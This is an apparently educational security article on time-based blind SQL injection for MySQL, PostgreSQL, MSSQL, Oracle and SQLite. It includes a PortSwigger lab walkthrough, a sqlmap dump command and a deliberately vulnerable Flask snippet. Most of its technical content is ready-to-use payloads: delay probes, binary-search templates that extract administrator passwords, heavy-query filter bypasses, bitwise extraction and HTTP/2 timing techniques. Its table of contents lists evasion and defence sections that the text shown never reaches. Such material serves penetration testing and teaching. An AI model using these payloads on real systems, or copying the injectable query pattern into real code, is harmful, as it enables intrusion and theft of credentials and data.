<p>
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span>&nbsp;
<span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span>&nbsp;
<span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-7</span>&nbsp;
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span>&nbsp;
<span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A05:2025</span>
</p>

# Time-Based Blind SQL Injection

**CAT-01 > SQL Injection > Time-Based Blind**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection & Validation](#detection--validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK)](#tactics-mitre-attck)
9. [Tools](#tools)
10. [Network Jitter Mitigation](#network-jitter-mitigation)
11. [Payload Crafting](#payload-crafting)
12. [Exploitation (10 Steps)](#exploitation-10-steps)
13. [Post-Exploitation](#post-exploitation)
14. [Detection Evasion](#detection-evasion)
15. [Variations & Edge Cases](#variations--edge-cases)
16. [Modern Stack Specifics](#modern-stack-specifics)
17. [Real-World Examples](#real-world-examples)
18. [Skill Progression Path](#skill-progression-path)
19. [Defensive Countermeasures](#defensive-countermeasures)
20. [References](#references)
21. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

Time-based blind SQL injection exploits a single side channel that no application hardening can suppress: the passage of time. The attacker injects conditional time-delay functions into SQL queries and measures HTTP response latency to infer boolean TRUE/FALSE conditions about the database. There is no data in the response body. There are no error messages. There are no content differences between success and failure. The only observable signal is whether the server took 5 seconds or 0.2 seconds to respond.

The mechanism is fundamental. Every major relational database ships with a function that pauses execution for a specified duration: MySQL provides `SLEEP()`, Microsoft SQL Server provides `WAITFOR DELAY`, PostgreSQL provides `pg_sleep()`, and Oracle provides `DBMS_PIPE.RECEIVE_MESSAGE()`. SQLite alone lacks a native sleep function, but achieves equivalent delays through computationally expensive operations like `RANDOMBLOB()` chained with `HEX()` and `UPPER()`. When an attacker wraps these delay functions inside a conditional expression -- `IF(condition, SLEEP(5), 0)` on MySQL or `CASE WHEN condition THEN pg_sleep(5) ELSE pg_sleep(0) END` on PostgreSQL -- the database pauses only when the condition evaluates to TRUE. By substituting different conditions and measuring whether each response is delayed, the attacker reconstructs arbitrary data from the database one character at a time.

This technique is the method of last resort in the SQL injection hierarchy. Classic in-band injection returns query results directly in the HTTP response. Error-based injection leaks data through database error messages. Union-based injection appends attacker-controlled rows to legitimate result sets. Boolean-based blind injection detects content differences between true and false conditions. Time-based blind injection requires none of these signals. It works when the application catches all errors gracefully, returns identical responses for valid and invalid queries, and reflects no query output whatsoever. The response body for a correct condition and an incorrect condition is byte-for-byte identical. Only timing differs.

The tradeoff is speed. Extracting a 20-character password via binary search requires approximately 140 requests (7 per character), each incurring the injected delay. At 5 seconds per TRUE condition, extracting a single password takes roughly 12 minutes under optimal conditions. A full database dump can take hours or days. This is the price of using time as the sole information channel. However, this disadvantage is increasingly mitigated by optimization techniques: binary search reduces queries per character from 96 (linear) to 7, bitwise extraction enables parallel character extraction, probabilistic language models (Hakuin, IEEE SPW 2023) achieve 3-26x speedups over sqlmap, and HTTP/2 single-packet timing (James Kettle, Black Hat USA 2024) detects delays as small as 200 microseconds -- reducing injected delays from seconds to sub-milliseconds and making extraction orders of magnitude faster.

The fundamental equation governing time-based blind SQL injection is Kettle's signal-to-noise formulation: `Attack success = Signal size / Noise level`. Signal is the injected delay. Noise is the combination of network jitter (packet round-trip variance), server-side jitter (CPU load, concurrent processing, virtualization effects, garbage collection), DNS resolution variance, TLS handshake variance, and load balancer routing. When noise exceeds signal, the attack becomes impractical. The attacker's task is to maximize signal (longer delays, signal amplification) and minimize noise (connection reuse, HTTP/2 multiplexing, statistical aggregation, baseline calibration).

Despite its slow extraction speed, time-based blind SQL injection has been the initial exploitation vector in multiple critical enterprise compromises. CVE-2023-48788 (Fortinet FortiClientEMS, CVSS 9.8) was confirmed exploitable using `WAITFOR DELAY '00:00:10'`, leading to unauthenticated RCE as NT AUTHORITY\SYSTEM. CVE-2024-22120 (Zabbix Server, CVSS 9.1) used `pg_sleep()` for time-based extraction of the entire database, escalating to admin privileges and RCE. CVE-2023-34362 (MOVEit Transfer, CVSS 9.8) was exploited as a zero-day by the Cl0p ransomware gang, compromising 2,500+ organizations and exposing 94+ million records. The technique has been present in the CWE Top 25 every year since 2019 and remains classified as OWASP A05:2025 Injection.

---

## Understanding From Zero

### The Core Concept (No Jargon)

Imagine you are standing in front of a thick concrete wall. You cannot see through it. You cannot hear anything from the other side. There are no windows, no cracks, no holes. The only thing you can do is knock.

When you knock on a solid section, the sound is dull and the wall does not vibrate. When you knock on a hollow section, there is a faint echo and the wall resonates slightly longer. You cannot see what is behind the hollow section, but you know something is there because the knock took longer to settle.

Time-based blind SQL injection works exactly like this. The database is behind the wall. The application will not show you any results, will not leak any errors, and returns the exact same page regardless of what you send. But you can ask it yes/no questions, and when the answer is "yes," you tell it to wait 5 seconds before responding. When the answer is "no," it responds immediately.

- "Is the first character of the admin password greater than 'm'?" Response in 0.3 seconds = no.
- "Is it greater than 'f'?" Response in 5.3 seconds = yes.
- "Is it greater than 'i'?" Response in 5.2 seconds = yes.
- "Is it greater than 'k'?" Response in 0.3 seconds = no.
- "Is it greater than 'j'?" Response in 5.3 seconds = yes.
- "Is it equal to 'k'?" Response in 0.2 seconds = no. Therefore the character is 'j' (but wait, > j was no and > i was yes, so it must be 'j').

Seven questions, and you know the first character. Repeat for each position. The delay is your echo. Time is the only signal.

### What's Actually Happening (Technical)

The application has code like this (Python/Flask example):

```python
# VULNERABLE: user input concatenated into SQL
tracking_id = request.cookies.get('TrackingId')
query = f"SELECT * FROM tracking WHERE id = '{tracking_id}'"
result = db.execute(query)
# Application returns 200 OK with identical content regardless of result
```

When the attacker sends this cookie:

```
TrackingId=abc' || (SELECT CASE WHEN (SUBSTRING(password,1,1)='s') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator') --
```

The database evaluates the condition. If the first character of the administrator's password IS 's', the database sleeps for 5 seconds before returning. If not, it returns immediately. The HTTP response body is identical in both cases. Only the response time differs.

### Why Standard Defenses Fail

Custom error pages do not help -- there are no errors involved. Response normalization does not help -- there are no content differences to normalize. HTTP response code filtering does not help -- the code is 200 in both cases. The only complete defense is parameterized queries, which separate SQL structure from data values entirely. Even query time limits are imperfect: they may break legitimate slow queries while the attacker simply calibrates below the threshold.

---

## Attack Surface Identification

### Primary Injection Points

| Vector | Example | Why Targeted |
|--------|---------|-------------|
| URL query parameters | `?id=1`, `?search=test`, `?sort=name` | Most common and most tested |
| POST body fields | `username=admin`, `email=x@y.com` | Login, registration, search forms |
| Cookie values | `TrackingId=abc123`, `session=xyz` | Developers rarely sanitize cookies |
| HTTP headers | `X-Forwarded-For`, `User-Agent`, `Referer` | Logged to database for analytics |
| JSON API fields | `{"filter": {"id": 1}}` | Modern APIs often construct dynamic queries |
| GraphQL arguments | `query { user(id: "1") { name } }` | Resolvers may concatenate arguments |
| REST path segments | `/api/users/1` | Mapped to WHERE clause by ORM |
| ORDER BY parameters | `?sort=name&dir=ASC` | Parameterization not possible for column names |
| LIMIT/OFFSET | `?page=1&per_page=20` | Integer injection in pagination |
| XML/SOAP elements | `<userId>1</userId>` | Legacy enterprise services |

### High-Value Targets for Time-Based Testing

1. **Endpoints with identical responses** -- Search pages that return "no results" whether the query is valid or invalid
2. **API endpoints returning fixed status codes** -- REST APIs that always return 200 with empty JSON
3. **Login forms** -- Always return "invalid credentials" regardless of injection
4. **Forgot password forms** -- Always return "if account exists, email sent"
5. **Analytics/tracking parameters** -- Cookie values, referrer headers processed silently
6. **ORDER BY / SORT parameters** -- Cannot use prepared statements for column names
7. **Batch/import endpoints** -- File upload handlers that process CSV/XML into SQL

---

## How It Works

```mermaid
sequenceDiagram
    participant Attacker
    participant WebApp
    participant Database

    Note over Attacker: Phase 1 - Confirm Injection
    Attacker->>WebApp: param=' OR SLEEP(5)-- -
    WebApp->>Database: SELECT * FROM t WHERE id='' OR SLEEP(5)-- -'
    Database-->>Database: Pauses 5 seconds
    Database->>WebApp: Result (after 5s)
    WebApp->>Attacker: Response (5.2s total)
    Note over Attacker: 5s delay = injectable

    Note over Attacker: Phase 2 - Conditional Logic
    Attacker->>WebApp: param=' AND IF(1=1, SLEEP(5), 0)-- -
    WebApp->>Database: ...IF(1=1, SLEEP(5), 0)...
    Database-->>Database: Condition TRUE -> sleeps 5s
    Database->>WebApp: Result (after 5s)
    WebApp->>Attacker: Response (5.2s) = TRUE confirmed

    Attacker->>WebApp: param=' AND IF(1=2, SLEEP(5), 0)-- -
    WebApp->>Database: ...IF(1=2, SLEEP(5), 0)...
    Database-->>Database: Condition FALSE -> no sleep
    Database->>WebApp: Result (immediate)
    WebApp->>Attacker: Response (0.2s) = FALSE confirmed

    Note over Attacker: Phase 3 - Binary Search Extraction
    Attacker->>WebApp: IF(ASCII(SUBSTR(password,1,1))>79, SLEEP(5), 0)
    WebApp->>Attacker: 5.2s = char > 79 (TRUE)
    Attacker->>WebApp: IF(ASCII(SUBSTR(password,1,1))>103, SLEEP(5), 0)
    WebApp->>Attacker: 0.2s = char <= 103 (FALSE)
    Attacker->>WebApp: IF(ASCII(SUBSTR(password,1,1))>91, SLEEP(5), 0)
    WebApp->>Attacker: 5.1s = char > 91 (TRUE)
    Note over Attacker: ...continue bisecting until char identified
    Note over Attacker: ~7 requests per character via binary search
```

---

## Detection & Validation

### Step 1: Unconditional Delay Probes

Inject a delay with no condition. If the response takes ~N seconds longer than normal, the injection point exists.

| Database | Probe Payload | Expected Signal |
|----------|--------------|----------------|
| MySQL | `' OR SLEEP(5)-- -` | +5s response time |
| PostgreSQL | `' \|\| pg_sleep(5)--` | +5s response time |
| MSSQL | `'; WAITFOR DELAY '0:0:5'--` | +5s response time |
| Oracle | `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--` | +5s response time |
| SQLite | `' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--` | +3-10s response time |

### Step 2: Conditional Verification

Send TRUE and FALSE conditions. TRUE should delay, FALSE should not.

```sql
-- MySQL
TRUE:  ' AND IF(1=1, SLEEP(5), 0)-- -        --> ~5s
FALSE: ' AND IF(1=2, SLEEP(5), 0)-- -        --> ~0s

-- PostgreSQL
TRUE:  '; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--    --> ~5s
FALSE: '; SELECT CASE WHEN (1=2) THEN pg_sleep(5) ELSE pg_sleep(0) END--    --> ~0s

-- MSSQL
TRUE:  '; IF (1=1) WAITFOR DELAY '0:0:5'--   --> ~5s
FALSE: '; IF (1=2) WAITFOR DELAY '0:0:5'--   --> ~0s

-- Oracle
TRUE:  ' AND 1=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- --> ~5s
FALSE: ' AND 1=(CASE WHEN (1=2) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- --> ~0s
```

### Step 3: Baseline Comparison

1. Send 10 normal requests, record response times
2. Calculate mean and standard deviation
3. A valid injection shows response time > mean + (delay - 0.5s)
4. Verify linearity: `SLEEP(3)` -> +3s, `SLEEP(6)` -> +6s, `SLEEP(9)` -> +9s

### Step 4: Rule Out False Positives

- Test the same payload with different delay values (3s, 5s, 10s) -- delay should scale linearly
- Send the payload 3-5 times -- delay should be consistent
- Send during different server load conditions -- delay should persist
- Compare TRUE vs FALSE in alternating pairs

---

## Beginner Lab Walkthrough

### PortSwigger Lab: "Blind SQL injection with time delays and information retrieval"

**Objective:** Extract the `administrator` password from the `users` table using time-based blind SQL injection in the `TrackingId` cookie. PostgreSQL backend.

**Step 1: Confirm injection exists**

Modify the `TrackingId` cookie:

```
TrackingId=xyz'||pg_sleep(10)--
```

Observe: Response takes ~10 seconds. The `TrackingId` value is injectable.

**Step 2: Confirm conditional logic works**

```
TrackingId=xyz';SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```

Response: ~10 seconds (TRUE condition triggers delay).

```
TrackingId=xyz';SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--
```

Response: ~0 seconds (FALSE condition, no delay). Conditional injection confirmed.

**Step 3: Verify the administrator user exists**

```
TrackingId=xyz';SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

Response: ~10 seconds. The `administrator` user exists in the `users` table.

**Step 4: Determine password length**

```
TrackingId=xyz';SELECT CASE WHEN (username='administrator' AND LENGTH(password)>1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

Response: ~10 seconds. Password is longer than 1 character. Repeat with increasing values:

- `LENGTH(password)>10` -> 10s delay (length > 10)
- `LENGTH(password)>15` -> 10s delay (length > 15)
- `LENGTH(password)>20` -> 0s (length <= 20)
- `LENGTH(password)>19` -> 10s delay (length > 19)
- `LENGTH(password)>20` -> 0s (confirmed: password is exactly 20 characters)

**Step 5: Extract password character by character**

Configure Burp Suite Intruder:
- Attack type: Sniper
- Payload position: the character being tested
- **Resource pool: Maximum concurrent requests = 1** (critical for timing accuracy)

For position 1:

```
TrackingId=xyz';SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

Iterate through `a-z` and `0-9` for each position. The payload that causes a ~10-second response reveals the correct character. Alternatively, use binary search with ASCII comparisons for faster extraction (7 requests per character instead of 36):

```
TrackingId=xyz';SELECT CASE WHEN (username='administrator' AND ASCII(SUBSTRING(password,1,1))>79) THEN pg_sleep(2) ELSE pg_sleep(0) END FROM users--
```

**Step 6: Automate with sqlmap**

```bash
sqlmap -u "https://target-lab.web-security-academy.net/filter?category=Gifts" \
  --cookie="TrackingId=xyz*; session=YOUR_SESSION" \
  --technique=T --time-sec=5 --dbms=postgresql \
  --threads=1 -D public -T users -C password \
  --where="username='administrator'" --dump
```

---

## Techniques

### Level 0: Understanding Timing as a Signal

Time-based blind SQL injection reduces database interaction to a binary channel: DELAY or NO DELAY. Every piece of information -- database version, table names, column names, row data -- is extracted through this single bit of information per query.

**The information channel:**
- 1 query = 1 bit of information (delayed = TRUE, not delayed = FALSE)
- 1 character = 7 bits (printable ASCII range 32-127)
- Binary search optimization: 7 queries per character (log2(96) ~ 6.6)
- 20-character string = ~140 queries minimum

**Why this is the technique of last resort:**

| SQLi Variant | Data per Request | Speed | Requirements |
|-------------|-----------------|-------|-------------|
| Union-Based | Full row | Fastest | Output reflection |
| Error-Based | ~100 bytes | Fast | Error messages displayed |
| Classic In-Band | Full result | Fast | Direct output |
| Boolean Blind | 1 bit | Moderate | Content difference |
| **Time-Based Blind** | **1 bit** | **Slowest** | **Nothing -- always works** |

### Level 1: Basic Delay Confirmation

The simplest payloads confirm whether the injection point reaches the database engine.

**MySQL:**
```sql
' AND SLEEP(5)-- -
' OR SLEEP(5)-- -
(SELECT 1 FROM (SELECT SLEEP(5))A)
1'=sleep(5)='1
```

**PostgreSQL:**
```sql
'; SELECT pg_sleep(5)--
' || pg_sleep(5)--
AND 1=(SELECT 1 FROM pg_sleep(5))
```

**MSSQL:**
```sql
'; WAITFOR DELAY '0:0:5'--
1; WAITFOR DELAY '0:0:5'--
'); WAITFOR DELAY '0:0:5'--
```

**Oracle:**
```sql
AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)--
```

**SQLite:**
```sql
AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))--
AND 1337=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))--
```

**Conditional confirmation (TRUE vs FALSE):**

```sql
-- MySQL: TRUE should delay, FALSE should not
' AND IF(1=1, SLEEP(5), 0)-- -
' AND IF(1=2, SLEEP(5), 0)-- -

-- MySQL XOR trick (always useful when AND/OR blocked)
'XOR(IF(NOW()=SYSDATE(),SLEEP(5),0))OR'
```

### Level 2: Conditional Extraction with Binary Search

Once conditional logic is confirmed, extract data character by character using binary search over the ASCII range.

**Algorithm (7 requests per character):**

```
Range: low=32, high=127
Step 1: mid=79.  ASCII(SUBSTR(data,pos,1)) > 79?  TRUE -> low=80
Step 2: mid=103. ASCII(SUBSTR(data,pos,1)) > 103? FALSE -> high=103
Step 3: mid=91.  ASCII(SUBSTR(data,pos,1)) > 91?  TRUE -> low=92
Step 4: mid=97.  ASCII(SUBSTR(data,pos,1)) > 97?  FALSE -> high=97
Step 5: mid=94.  ASCII(SUBSTR(data,pos,1)) > 94?  TRUE -> low=95
Step 6: mid=96.  ASCII(SUBSTR(data,pos,1)) > 96?  FALSE -> high=96
Step 7: mid=95.  ASCII(SUBSTR(data,pos,1)) > 95?  TRUE -> low=96
Result: low=high=96 -> chr(96) = backtick, but high=96 from step 6, so value is 96
```

**Extraction speed comparison:**

| Method | Queries per Character | 20-char password (5s delay) | 20-char password (2s delay) |
|--------|----------------------|----------------------------|----------------------------|
| Linear brute force (worst) | 96 | ~2.7 hours | ~1.1 hours |
| Linear brute force (average) | 48 | ~1.3 hours | ~32 minutes |
| Binary search | 7 | ~11.7 minutes | ~4.7 minutes |
| Bitwise extraction | 7-8 | ~11.7-13.3 minutes | ~4.7-5.3 minutes |

**Binary search templates per database:**

MySQL:
```sql
' AND IF(ASCII(SUBSTRING((SELECT password FROM users LIMIT 0,1),{pos},1))>{mid}, SLEEP(5), 0)-- -
```

PostgreSQL:
```sql
'; SELECT CASE WHEN ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),{pos},1))>{mid} THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

MSSQL:
```sql
'; IF ASCII(SUBSTRING((SELECT TOP 1 password FROM users),{pos},1))>{mid} WAITFOR DELAY '0:0:5'--
```

Oracle:
```sql
AND 1=(SELECT CASE WHEN ASCII(SUBSTR((SELECT password FROM users WHERE ROWNUM=1),{pos},1))>{mid} THEN DBMS_PIPE.RECEIVE_MESSAGE('x',5) ELSE 1 END FROM dual)
```

SQLite:
```sql
AND CASE WHEN UNICODE(SUBSTR((SELECT password FROM users LIMIT 1),{pos},1))>{mid} THEN LIKE('A',UPPER(HEX(RANDOMBLOB(500000000/2)))) ELSE 0 END
```

**Data length determination (always extract length before characters):**

```sql
-- MySQL
' AND IF(LENGTH(DATABASE())={n}, SLEEP(5), 0)-- -

-- PostgreSQL
'; SELECT CASE WHEN LENGTH(password)>{n} THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--

-- MSSQL
'; IF LEN(DB_NAME())>{n} WAITFOR DELAY '0:0:5'--
```

### Level 3: Heavy Query Techniques (When SLEEP is Blocked)

When WAFs, application filters, or database configuration block native delay functions (`SLEEP`, `WAITFOR`, `pg_sleep`, `DBMS_PIPE`), heavy queries force delays through computationally expensive operations. The database cannot distinguish between a "legitimate" expensive query and a deliberately injected one.

#### Principle

Cross-join system catalog tables to produce massive Cartesian products. A table with 500 rows cross-joined 3 times produces 125,000,000 rows. The `COUNT(*)` aggregation forces the database to process every row, creating a measurable delay.

#### MySQL Heavy Queries
```sql
-- 3-way Cartesian on information_schema (5-15 seconds typical)
' OR (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C) > 0-- -

-- Conditional extraction with heavy query
' OR IF(condition, (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C), 0)-- -

-- BENCHMARK alternative (CPU-intensive, not wall-clock)
' AND BENCHMARK(10000000, SHA1('test'))-- -
' AND IF(condition, BENCHMARK(10000000, MD5('x')), 0)-- -
```

#### PostgreSQL Heavy Queries
```sql
-- GENERATE_SERIES (primary method)
' OR (SELECT COUNT(*) FROM GENERATE_SERIES(1, 5000000)) > 0-- -

-- Recursive CTE
' OR (WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 5000000) SELECT COUNT(*) FROM r) > 0-- -

-- Cartesian on pg_catalog
' OR (SELECT COUNT(*) FROM pg_catalog.pg_class A, pg_catalog.pg_class B, pg_catalog.pg_class C) > 0-- -
```

#### MSSQL Heavy Queries
```sql
-- Cartesian on system views (Chema Alonso technique, DEF CON 16)
' AND (SELECT COUNT(*) FROM sysusers AS s1, sysusers AS s2, sysusers AS s3, sysusers AS s4, sysusers AS s5, sysusers AS s6, sysusers AS s7, sysusers AS s8) > 0-- -

-- Recursive CTE (must override default 100 limit)
'; WITH r AS (SELECT 1 AS n UNION ALL SELECT n+1 FROM r WHERE n < 5000000) SELECT COUNT(*) FROM r OPTION (MAXRECURSION 0);--

-- CPU loop
DECLARE @i INT SELECT @i = 0 WHILE @i < 0xAFFFF BEGIN SELECT @i = @i + 1 END
```

#### Oracle Heavy Queries
```sql
-- Cartesian on all_objects (primary for Oracle due to no stacked queries)
' AND (SELECT COUNT(*) FROM all_objects A, all_objects B, all_objects C) > 0-- -

-- CONNECT BY hierarchical query
' OR (SELECT COUNT(*) FROM (SELECT 1 FROM dual CONNECT BY LEVEL <= 5000000)) > 0-- -

-- May need 7+ joins for databases with few objects
' AND (SELECT COUNT(*) FROM all_users A, all_users B, all_users C, all_users D, all_users E, all_users F, all_users G) > 0-- -
```

#### SQLite Heavy Queries
```sql
-- RANDOMBLOB (primary and often ONLY method)
' AND 1=LIKE('ABCDEFG', UPPER(HEX(RANDOMBLOB(500000000/2))))-- -

-- ZEROBLOB variant
' AND LENGTH(ZEROBLOB(800000000)) > 0-- -

-- Recursive CTE (SQLite 3.8.3+)
' AND (WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 10000000) SELECT COUNT(*) FROM r) > 0-- -
```

#### Calibration Strategy

1. Start with 2 cross-joined system tables, measure delay
2. If too fast (< 2 seconds), add another join
3. If too slow (> 15 seconds), add a `WHERE` clause to limit rows
4. Target 3-5 second delay for reliable detection
5. Always calibrate per-target -- delay depends on database size, server hardware, and concurrent load
6. Heavy queries are non-deterministic: use 2-3x margin over detection threshold and verify with multiple samples

### Level 4: Bit-Level Extraction, Adaptive Calibration, and Alternative Functions

#### Bitwise Extraction (Chris Anley Technique)

Extract individual bits of each ASCII byte. 7-8 requests per character, but each request is independent and can be parallelized.

```sql
-- MSSQL: extract each bit of each byte
DECLARE @s VARCHAR(8000) SELECT @s = DB_NAME()
IF (ASCII(SUBSTRING(@s, 1, 1)) & 1) > 0 WAITFOR DELAY '0:0:5'    -- bit 0
IF (ASCII(SUBSTRING(@s, 1, 1)) & 2) > 0 WAITFOR DELAY '0:0:5'    -- bit 1
IF (ASCII(SUBSTRING(@s, 1, 1)) & 4) > 0 WAITFOR DELAY '0:0:5'    -- bit 2
IF (ASCII(SUBSTRING(@s, 1, 1)) & 8) > 0 WAITFOR DELAY '0:0:5'    -- bit 3
IF (ASCII(SUBSTRING(@s, 1, 1)) & 16) > 0 WAITFOR DELAY '0:0:5'   -- bit 4
IF (ASCII(SUBSTRING(@s, 1, 1)) & 32) > 0 WAITFOR DELAY '0:0:5'   -- bit 5
IF (ASCII(SUBSTRING(@s, 1, 1)) & 64) > 0 WAITFOR DELAY '0:0:5'   -- bit 6
-- Reconstruct: sum all bit values where delay was observed
```

**Advantage:** Each bit extraction is independent, enabling 7 parallel requests per character. With HTTP/2 multiplexing, this extracts a full character in a single round trip.

#### MySQL Alternative Delay Functions

When `SLEEP` is filtered, these alternatives achieve equivalent delays:

```sql
-- BENCHMARK: CPU-intensive iteration (available since MySQL 3.23)
' AND BENCHMARK(10000000, MD5('x'))-- -
' AND BENCHMARK(10000000, SHA1('test'))-- -

-- GET_LOCK: blocks for timeout if lock held by another session
' OR GET_LOCK('sqli_lock', 5)-- -
-- Self-blocking on MySQL < 5.7:
' OR (SELECT GET_LOCK('a',0) + GET_LOCK('a',5))-- -

-- ELT function wrapper
' OR ELT(1=1, SLEEP(5))-- -

-- MAKE_SET function wrapper
' OR MAKE_SET(1, SLEEP(5))-- -
```

#### Adaptive Delay Calibration

Different servers require different delay values. A fast API server (5ms baseline) only needs 200ms delay, while a loaded CMS (500ms baseline) needs 10+ seconds.

**Algorithm:**
1. Measure baseline: 10-20 normal requests, calculate mean, stddev, P95, P99
2. Calculate minimum delay: `P99 + (3 * stddev)`, minimum 0.5 seconds
3. Verify: inject `SLEEP(calculated_delay)`, confirm response time = mean + delay (+/- 1 stddev)
4. Recalibrate every N requests to adapt to changing server load
5. If 429 (rate limited), reduce request frequency; if consecutive timeouts, increase delay

#### Parallel Extraction Strategies

```
Strategy 1: Bit-Level Parallelism
  Send 7 concurrent requests, each testing one bit of the character
  7x speedup per character (one round = one full character)

Strategy 2: Position-Level Parallelism
  Different connections extract different character positions simultaneously
  N threads = N positions extracted in parallel

Strategy 3: HTTP/2 Multiplexed Batch
  Pack 50-100 probes into a single HTTP/2 connection
  Send as single TCP burst, process response ordering in parallel
```

### Level 5: HTTP/2 Single-Packet Timing, Timeless Timing Attacks, and ML Optimization

#### HTTP/2 Single-Packet Timing (James Kettle, Black Hat USA 2024)

James Kettle's "Listen to the Whispers" research (Black Hat USA 2024, DEF CON 32) transformed time-based blind injection from a noisy, multi-second attack into a precise, sub-millisecond technique. The core achievement: detecting timing differences as small as **200 microseconds (0.2ms)** -- a 150x improvement over the previous practical limit of ~30ms.

**Mechanism:**

The fundamental problem with traditional time-based injection is network jitter. Sending two requests "simultaneously" does not work -- they arrive at different times, and jitter masks small timing differences. The single-packet attack solves this using HTTP/2 multiplexing:

1. Open a single HTTP/2 connection to the target
2. Prepare multiple requests but withhold the final byte of each
3. Wait until all request headers are at the server
4. Send the final bytes of ALL requests simultaneously -- the OS coalesces them into a single TCP packet
5. All requests arrive and begin processing at the same instant
6. Measure which response arrives first -- relative ordering reveals timing differences

**Refined dual-packet synchronization:** Disable `TCP_NODELAY`, send a PING frame (sacrificial packet ensuring OS coalesces subsequent frames), then send HTTP/2 headers with body data withheld except the final byte, wait ~100ms, send another PING frame, and complete all final frames.

**Result:** "20 HTTP/2 requests from Melbourne to Dublin (~17,000km) with a median spread of 1ms."

**Application to SQL injection:**

Instead of `SLEEP(5)` (trivially detected by WAFs), use micro-delays:

```sql
-- Lightweight conditional delay detectable via response ordering
' OR IF(ASCII(SUBSTR(user(),1,1))>64, BENCHMARK(100, SHA1('x')), 0)-- -
-- Only ~100 microseconds difference, invisible to WAFs, detectable via HTTP/2

-- Even lighter: subquery count difference
' OR IF(condition, (SELECT COUNT(*) FROM information_schema.columns LIMIT 100), 0)-- -
-- A few milliseconds -- enough with single-packet timing
```

**Statistical approach (Kettle):**
- Take 30 measurements per payload pair
- Compare bottom quartile of response times (filters out noise-dominated outliers)
- Report findings when "response order was at least 80% biased toward one payload"
- Detects SQL injection via `'` vs `''` through sub-millisecond timing differentials

**Detection sensitivity comparison:**

| Method | Minimum Detectable Delay | Reliability |
|--------|-------------------------|-------------|
| Traditional sequential | ~200ms | Low (jitter-dependent) |
| HTTP/1.1 last-byte sync | ~10ms | Medium |
| HTTP/2 single-packet | ~200us (0.2ms) | High |
| HTTP/2 timeless timing | ~100ns (lab) | Very high |

#### Timeless Timing Attacks (Van Goethem et al., USENIX Security 2020)

"Timeless Timing Attacks: Exploiting Concurrency to Leak Secrets over Remote Connections" eliminates network jitter entirely by measuring **relative** processing time instead of absolute response time.

**Concept:** Send two requests concurrently in a single TCP packet -- a baseline request and an injection request. Do NOT measure how long each takes. Instead, observe which response arrives FIRST. If the injection request consistently arrives later, the condition was TRUE (delay occurred). Network jitter affects both requests identically, so it cancels out.

**Protocol requirements:**
- **HTTP/2:** Place two requests into a single TCP packet via multiplexing. Response order reveals the timing difference. Most precise.
- **HTTP/1.1 (degraded):** Use "last-byte sync" technique -- send all-but-last-byte of both requests, then send final bytes near-simultaneously. Less precise but still effective.

**Improvement over classical timing:**

| Metric | Classical Remote Timing | Timeless Timing |
|--------|------------------------|-----------------|
| Minimum detectable difference | ~10 microseconds | ~100 nanoseconds |
| Network jitter impact | Major | Eliminated |
| Requests per measurement | 1 | 2 (concurrent pair) |
| Statistical samples needed | 1000s | 20-50 |

**Application to blind SQLi:**

```python
# Pseudocode: Timeless timing SQLi extraction
def extract_bit(position, bit_value):
    baseline_request = "GET /search?q=test HTTP/2"
    inject_request = f"GET /search?q=' OR IF(ASCII(SUBSTR(user(),{position},1))&{bit_value}, " \
                     f"BENCHMARK(1000,SHA1('x')),0)-- - HTTP/2"

    results = []
    for _ in range(50):  # 50 measurement pairs
        order = send_concurrent_pair(baseline_request, inject_request)
        results.append(order)

    inject_slower_ratio = results.count('baseline_first') / len(results)
    return 1 if inject_slower_ratio > 0.80 else 0
```

#### Hakuin: ML-Optimized Blind SQL Injection (IEEE SPW 2023)

Hakuin (Pruzinec & Nguyen, IEEE Security & Privacy Workshops 2023) applies probabilistic language models to predict database content, dramatically reducing the number of queries needed for extraction.

**Key innovations:**
- Language models trained on millions of Stack Exchange table/column names predict schema elements (6x faster schema extraction)
- Adaptive language models learn from previously extracted content to predict subsequent characters (3.2x faster for general data)
- Columns with limited value sets (enums, status codes) see 26x speedups
- Ternary queries (three-way splits), opportunistic string guessing, and parallelized queries combined for optimal efficiency

